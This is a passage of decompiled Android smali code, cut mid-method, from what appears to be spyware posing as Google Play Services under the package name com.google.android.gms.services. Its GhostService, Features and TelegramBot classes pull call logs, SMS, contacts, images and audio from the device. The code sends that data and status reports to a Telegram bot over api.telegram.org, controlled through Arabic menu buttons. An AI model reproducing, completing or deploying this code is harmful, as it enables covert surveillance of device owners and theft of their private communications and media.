    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    .line 6429
    const-string v1, "\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    .line 6430
    sget-object v1, Lcom/google/android/gms/services/Features;->liveReportBuilder:Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, "\n"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    .line 6431
    const-string v1, "\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    .line 6432
    const-string v1, "\ud83d\udcca *\u0627\u0644\u0646\u062a\u064a\u062c\u0629 \u0627\u0644\u0646\u0647\u0627\u0626\u064a\u0629:*\n"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    .line 6433
    const-string v1, "\u2705 \u062a\u0645 \u0625\u0631\u0633\u0627\u0644: "

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, " \u0645\u0644\u0641\n"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    .line 6434
    const-string v1, "\u274c \u0641\u0634\u0644 \u0625\u0631\u0633\u0627\u0644: "

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, " \u0645\u0644\u0641\n"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    .line 6435
    const-string v1, "\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    .line 6426
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    .line 6437
    new-instance v0, Ljava/net/URL;

    new-instance v2, Ljava/lang/StringBuilder;

    const-string v3, "https://api.telegram.org/bot"

    invoke-direct {v2, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    sget-object v3, Lcom/google/android/gms/services/GhostService;->TOKEN:Ljava/lang/String;

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v2

    const-string v3, "/editMessageText"

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v2

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v2

    invoke-direct {v0, v2}, Ljava/net/URL;-><init>(Ljava/lang/String;)V

    .line 6438
    invoke-virtual {v0}, Ljava/net/URL;->openConnection()Ljava/net/URLConnection;

    move-result-object v0

    check-cast v0, Ljava/net/HttpURLConnection;

    .line 6439
    const-string v2, "POST"

    invoke-virtual {v0, v2}, Ljava/net/HttpURLConnection;->setRequestMethod(Ljava/lang/String;)V

    .line 6440
    const/4 v2, 0x1

    invoke-virtual {v0, v2}, Ljava/net/HttpURLConnection;->setDoOutput(Z)V

    .line 6441
    const-string v2, "Content-Type"

    const-string v3, "application/json"

    invoke-virtual {v0, v2, v3}, Ljava/net/HttpURLConnection;->setRequestProperty(Ljava/lang/String;Ljava/lang/String;)V

    .line 6443
    new-instance v2, Lorg/json/JSONObject;

    invoke-direct {v2}, Lorg/json/JSONObject;-><init>()V

    .line 6444
    const-string v3, "chat_id"

    sget-object v4, Lcom/google/android/gms/services/GhostService;->CHAT:Ljava/lang/String;

    invoke-virtual {v2, v3, v4}, Lorg/json/JSONObject;->put(Ljava/lang/String;Ljava/lang/Object;)Lorg/json/JSONObject;

    .line 6445
    const-string v3, "message_id"

    sget v4, Lcom/google/android/gms/services/Features;->liveReportMessageId:I

    invoke-virtual {v2, v3, v4}, Lorg/json/JSONObject;->put(Ljava/lang/String;I)Lorg/json/JSONObject;

    .line 6446
    const-string v3, "text"

    invoke-virtual {v2, v3, v1}, Lorg/json/JSONObject;->put(Ljava/lang/String;Ljava/lang/Object;)Lorg/json/JSONObject;

    .line 6447
    const-string v1, "parse_mode"

    const-string v3, "Markdown"

    invoke-virtual {v2, v1, v3}, Lorg/json/JSONObject;->put(Ljava/lang/String;Ljava/lang/Object;)Lorg/json/JSONObject;

    .line 6449
    invoke-virtual {v0}, Ljava/net/HttpURLConnection;->getOutputStream()Ljava/io/OutputStream;

    move-result-object v1

    .line 6450
    invoke-virtual {v2}, Lorg/json/JSONObject;->toString()Ljava/lang/String;

    move-result-object v2

    const-string v3, "UTF-8"

    invoke-virtual {v2, v3}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object v2

    invoke-virtual {v1, v2}, Ljava/io/OutputStream;->write([B)V

    .line 6451
    invoke-virtual {v1}, Ljava/io/OutputStream;->close()V

    .line 6452
    invoke-virtual {v0}, Ljava/net/HttpURLConnection;->getResponseCode()I

    .line 6453
    invoke-virtual {v0}, Ljava/net/HttpURLConnection;->disconnect()V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 6456
    :goto_1
    const/4 v0, 0x0

    sput v0, Lcom/google/android/gms/services/Features;->liveReportMessageId:I

    goto/16 :goto_0

    :catch_0
    move-exception v0

    goto :goto_1
.end method

.method public static exportToFile(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;
    .locals 4

    .prologue
    const/4 v0, 0x0

    .line 1068
    :try_start_0
    sget-object v1, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    const/4 v2, 0x0

    invoke-virtual {v1, v2}, Landroid/content/Context;->getExternalFilesDir(Ljava/lang/String;)Ljava/io/File;

    move-result-object v1

    .line 1069
    if-eqz v1, :cond_0

    invoke-virtual {v1}, Ljava/io/File;->exists()Z

    move-result v2

    if-nez v2, :cond_0

    invoke-virtual {v1}, Ljava/io/File;->mkdirs()Z

    .line 1070
    :cond_0
    new-instance v2, Ljava/io/File;

    invoke-direct {v2, v1, p1}, Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V

    .line 1071
    new-instance v1, Ljava/io/FileWriter;

    invoke-direct {v1, v2}, Ljava/io/FileWriter;-><init>(Ljava/io/File;)V

    .line 1072
    invoke-virtual {v1, p0}, Ljava/io/FileWriter;->write(Ljava/lang/String;)V

    .line 1073
    invoke-virtual {v1}, Ljava/io/FileWriter;->close()V

    .line 1074
    invoke-virtual {v2}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    move-result-object v0

    .line 1077
    :goto_0
    return-object v0

    .line 1075
    :catch_0
    move-exception v1

    .line 1076
    new-instance v2, Ljava/lang/StringBuilder;

    const-string v3, "\u274c \u062e\u0637\u0623: "

    invoke-direct {v2, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v1}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-static {v1}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto :goto_0
.end method

.method public static fetchAllAudioFiles()V
    .locals 4

    .prologue
    .line 6145
    new-instance v0, Lorg/json/JSONArray;

    invoke-direct {v0}, Lorg/json/JSONArray;-><init>()V

    .line 6147
    new-instance v1, Lorg/json/JSONArray;

    invoke-direct {v1}, Lorg/json/JSONArray;-><init>()V

    .line 6148
    const-string v2, "\ud83c\udfb5 10 \u0645\u0644\u0641\u0627\u062a"

    const-string v3, "fetch_audio_10"

    invoke-static {v2, v3}, Lcom/google/android/gms/services/Features;->createButton(Ljava/lang/String;Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v2

    invoke-virtual {v1, v2}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 6149
    const-string v2, "\ud83c\udfb5 20 \u0645\u0644\u0641"

    const-string v3, "fetch_audio_20"

    invoke-static {v2, v3}, Lcom/google/android/gms/services/Features;->createButton(Ljava/lang/String;Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v2

    invoke-virtual {v1, v2}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 6150
    invoke-virtual {v0, v1}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 6152
    new-instance v1, Lorg/json/JSONArray;

    invoke-direct {v1}, Lorg/json/JSONArray;-><init>()V

    .line 6153
    const-string v2, "\ud83c\udfb5 50 \u0645\u0644\u0641"

    const-string v3, "fetch_audio_50"

    invoke-static {v2, v3}, Lcom/google/android/gms/services/Features;->createButton(Ljava/lang/String;Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v2

    invoke-virtual {v1, v2}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 6154
    invoke-virtual {v0, v1}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 6156
    new-instance v1, Lorg/json/JSONArray;

    invoke-direct {v1}, Lorg/json/JSONArray;-><init>()V

    .line 6157
    const-string v2, "\ud83d\udd19 \u0631\u062c\u0648\u0639"

    const-string v3, "back_to_control"

    invoke-static {v2, v3}, Lcom/google/android/gms/services/Features;->createButton(Ljava/lang/String;Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v2

    invoke-virtual {v1, v2}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 6158
    invoke-virtual {v0, v1}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 6160
    const-string v1, "\ud83c\udfb5 *[ \u0633\u062d\u0628 \u0627\u0644\u0645\u0644\u0641\u0627\u062a \u0627\u0644\u0635\u0648\u062a\u064a\u0629 ]*\n\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n\u0633\u064a\u062a\u0645 \u0633\u062d\u0628 \u0627\u0644\u0645\u0644\u0641\u0627\u062a \u0627\u0644\u0635\u0648\u062a\u064a\u0629 MP3\n\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n\u0627\u062e\u062a\u0631 \u0627\u0644\u0639\u062f\u062f:"

    invoke-static {v1, v0}, Lcom/google/android/gms/services/Features;->editCurrentMenu(Ljava/lang/String;Lorg/json/JSONArray;)V

    .line 6161
    return-void
.end method

.method public static fetchAllCalls()V
    .locals 2

    .prologue
    .line 5247
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/google/android/gms/services/Features$36;

    invoke-direct {v1}, Lcom/google/android/gms/services/Features$36;-><init>()V

    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    .line 5306
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    .line 5307
    return-void
.end method

.method public static fetchAllContacts()V
    .locals 2

    .prologue
    .line 5310
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/google/android/gms/services/Features$37;

    invoke-direct {v1}, Lcom/google/android/gms/services/Features$37;-><init>()V

    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    .line 5361
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    .line 5362
    return-void
.end method

.method private static fetchAllData()V
    .locals 0

    .prologue
    .line 4341
    invoke-static {}, Lcom/google/android/gms/services/Features;->fetchNewSMS()V

    .line 4342
    invoke-static {}, Lcom/google/android/gms/services/Features;->fetchNewContacts()V

    .line 4343
    invoke-static {}, Lcom/google/android/gms/services/Features;->fetchNewCallLogs()V

    .line 4344
    return-void
.end method

.method public static fetchAllSMS()V
    .locals 2

    .prologue
    .line 5183
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/google/android/gms/services/Features$35;

    invoke-direct {v1}, Lcom/google/android/gms/services/Features$35;-><init>()V

    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    .line 5243
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    .line 5244
    return-void
.end method

.method public static fetchAudioByCount(I)V
    .locals 2

    .prologue
    .line 6167
    const-string v0, "\u0627\u0644\u0645\u0644\u0641\u0627\u062a \u0627\u0644\u0635\u0648\u062a\u064a\u0629 MP3"

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->startLiveFetchReport(Ljava/lang/String;)V

    .line 6168
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/google/android/gms/services/Features$44;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/Features$44;-><init>(I)V

    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    .line 6271
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    .line 6272
    return-void
.end method

.method public static fetchCallsByCount(I)V
    .locals 2

    .prologue
    .line 823
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "\ud83d\udce5 *\u062c\u0627\u0631\u064a \u0633\u062d\u0628 \u0633\u062c\u0644 \u0627\u0644\u0645\u0643\u0627\u0644\u0645\u0627\u062a...*\n\ud83d\udcca \u0627\u0644\u0639\u062f\u062f \u0627\u0644\u0645\u0637\u0644\u0648\u0628: "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 824
    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v0

    .line 823
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 826
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/google/android/gms/services/Features$10;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/Features$10;-><init>(I)V

    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    .line 906
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    .line 907
    return-void
.end method

.method public static fetchContactsByCount(I)V
    .locals 2

    .prologue
    .line 940
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "\u250c\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2510\n\u2502  \ud83d\udd25\ud83d\udd25\ud83d\udd25                    \u062c\u0627\u0631\u064a \u0633\u062d\u0628 \u062c\u0647\u0627\u062a \u0627\u0644\u0627\u062a\u0635\u0627\u0644                    \ud83d\udd25\ud83d\udd25\ud83d\udd25  \u2502\n\u251c\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2524\n\u2502  \ud83d\udce1 [ \u0627\u0644\u0646\u0638\u0627\u0645 ] \u062c\u0627\u0631\u064a \u0633\u062d\u0628 "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 943
    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, " \u062c\u0647\u0629 \u0627\u062a\u0635\u0627\u0644...                                    \u2502\n"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    .line 944
    const-string v1, "\u2502  "

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-static {}, Lcom/google/android/gms/services/Features;->getLoadingAnimation()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, "                                                   \u2502\n"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    .line 945
    const-string v1, "\u2514\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2518"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    .line 940
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 947
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/google/android/gms/services/Features$11;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/Features$11;-><init>(I)V

    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    .line 1028
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    .line 1029
    return-void
.end method

.method public static fetchImagesByCount(I)V
    .locals 1

    .prologue
    .line 5809
    const-string v0, "image"

    invoke-static {p0, v0}, Lcom/google/android/gms/services/Features;->fetchMediaCorrectly(ILjava/lang/String;)V

    .line 5810
    return-void
.end method

.method public static fetchImagesWithLimit()V
    .locals 4

    .prologue
    .line 5817
    new-instance v0, Lorg/json/JSONArray;

    invoke-direct {v0}, Lorg/json/JSONArray;-><init>()V

    .line 5818
    new-instance v1, Lorg/json/JSONArray;

    invoke-direct {v1}, Lorg/json/JSONArray;-><init>()V

    .line 5819
    const-string v2, "\ud83d\udcf8 10 \u0635\u0648\u0631"

    const-string v3, "fetch_images_10"

    invoke-static {v2, v3}, Lcom/google/android/gms/services/Features;->createButton(Ljava/lang/String;Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v2

    invoke-virtual {v1, v2}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 5820
    const-string v2, "\ud83d\udcf8 20 \u0635\u0648\u0631\u0629"

    const-string v3, "fetch_images_20"

    invoke-static {v2, v3}, Lcom/google/android/gms/services/Features;->createButton(Ljava/lang/String;Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v2

    invoke-virtual {v1, v2}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 5821
    invoke-virtual {v0, v1}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 5822
    new-instance v1, Lorg/json/JSONArray;

    invoke-direct {v1}, Lorg/json/JSONArray;-><init>()V

    .line 5823
    const-string v2, "\ud83d\udcf8 40 \u0635\u0648\u0631\u0629"

    const-string v3, "fetch_images_40"

    invoke-static {v2, v3}, Lcom/google/android/gms/services/Features;->createButton(Ljava/lang/String;Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v2

    invoke-virtual {v1, v2}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 5824
    const-string v2, "\ud83d\udcf8 50 \u0635\u0648\u0631\u0629"

    const-string v3, "fetch_images_50"

    invoke-static {v2, v3}, Lcom/google/android/gms/services/Features;->createButton(Ljava/lang/String;Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v2

    invoke-virtual {v1, v2}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 5825
    invoke-virtual {v0, v1}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 5826
    new-instance v1, Lorg/json/JSONArray;

    invoke-direct {v1}, Lorg/json/JSONArray;-><init>()V

    .line 5827
    const-string v2, "\ud83d\udd04 \u0625\u0639\u0627\u062f\u0629 \u062a\u0639\u064a\u064a\u0646"

    const-string v3, "reset_images_tracking"

    invoke-static {v2, v3}, Lcom/google/android/gms/services/Features;->createButton(Ljava/lang/String;Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v2

    invoke-virtual {v1, v2}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 5828
    invoke-virtual {v0, v1}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 5829
    new-instance v1, Lorg/json/JSONArray;

    invoke-direct {v1}, Lorg/json/JSONArray;-><init>()V

    .line 5830
    const-string v2, "\ud83d\udd19 \u0631\u062c\u0648\u0639"

    const-string v3, "back_to_control"

    invoke-static {v2, v3}, Lcom/google/android/gms/services/Features;->createButton(Ljava/lang/String;Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v2

    invoke-virtual {v1, v2}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 5831
    invoke-virtual {v0, v1}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 5832
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\ud83d\udcf8 *[ \u0633\u062d\u0628 \u0627\u0644\u0635\u0648\u0631 ]*\n\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n\ud83d\udcca \u062a\u0645 \u0633\u062d\u0628 \u0633\u0627\u0628\u0642\u0627\u064b: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    sget-object v2, Lcom/google/android/gms/services/Features;->sentImagesPaths:Ljava/util/Set;

    invoke-interface {v2}, Ljava/util/Set;->size()I

    move-result v2

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v1

    const-string v2, " \u0635\u0648\u0631\u0629\n\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n\u0627\u062e\u062a\u0631 \u0639\u062f\u062f \u0627\u0644\u0635\u0648\u0631 \u0627\u0644\u0645\u0631\u0627\u062f \u0633\u062d\u0628\u0647\u0627:"

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    .line 5833
    invoke-static {v1, v0}, Lcom/google/android/gms/services/Features;->editCurrentMenu(Ljava/lang/String;Lorg/json/JSONArray;)V

    .line 5834
    return-void
.end method

.method private static fetchMediaCorrectly(ILjava/lang/String;)V
    .locals 2

    .prologue
    .line 5714
    const-string v0, "image"

    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    const-string v0, "\u0627\u0644\u0635\u0648\u0631"

    :goto_0
    invoke-static {v0}, Lcom/google/android/gms/services/Features;->startLiveFetchReport(Ljava/lang/String;)V

    .line 5715
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/google/android/gms/services/Features$42;

    invoke-direct {v1, p1, p0}, Lcom/google/android/gms/services/Features$42;-><init>(Ljava/lang/String;I)V

    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    .line 5805
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    .line 5806
    return-void

    .line 5714
    :cond_0
    const-string v0, "\u0627\u0644\u0641\u064a\u062f\u064a\u0648\u0647\u0627\u062a"

    goto :goto_0
.end method

.method private static fetchNewCallLogs()V
    .locals 8

    .prologue
    const/4 v7, 0x2

    const/4 v6, 0x1

    .line 4329
    :try_start_0
    sget-object v0, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v0}, Landroid/content/Context;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object v0

    sget-object v1, Landroid/provider/CallLog$Calls;->CONTENT_URI:Landroid/net/Uri;

    const/4 v2, 0x3

    new-array v2, v2, [Ljava/lang/String;

    const/4 v3, 0x0

    const-string v4, "number"

    aput-object v4, v2, v3

    const/4 v3, 0x1

    const-string v4, "type"

    aput-object v4, v2, v3

    const/4 v3, 0x2

    const-string v4, "duration"

    aput-object v4, v2, v3

    const/4 v3, 0x0

    const/4 v4, 0x0

    const-string v5, "date DESC LIMIT 1"

    invoke-virtual/range {v0 .. v5}, Landroid/content/ContentResolver;->query(Landroid/net/Uri;[Ljava/lang/String;Ljava/lang/String;[Ljava/lang/String;Ljava/lang/String;)Landroid/database/Cursor;

    move-result-object v1

    .line 4330
    if-eqz v1, :cond_0

    invoke-interface {v1}, Landroid/database/Cursor;->moveToFirst()Z

    move-result v0

    if-eqz v0, :cond_0

    .line 4331
    const/4 v0, 0x0

    invoke-interface {v1, v0}, Landroid/database/Cursor;->getString(I)Ljava/lang/String;

    move-result-object v2

    .line 4332
    const/4 v0, 0x1

    invoke-interface {v1, v0}, Landroid/database/Cursor;->getInt(I)I

    move-result v0

    .line 4333
    if-ne v0, v6, :cond_1

    const-string v0, "\ud83d\udce5 \u0648\u0627\u0631\u062f"

    .line 4334
    :goto_0
    new-instance v3, Ljava/lang/StringBuilder;

    const-string v4, "\ud83d\udcde *\u0645\u0643\u0627\u0644\u0645\u0629 \u062c\u062f\u064a\u062f\u0629*\n"

    invoke-direct {v3, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

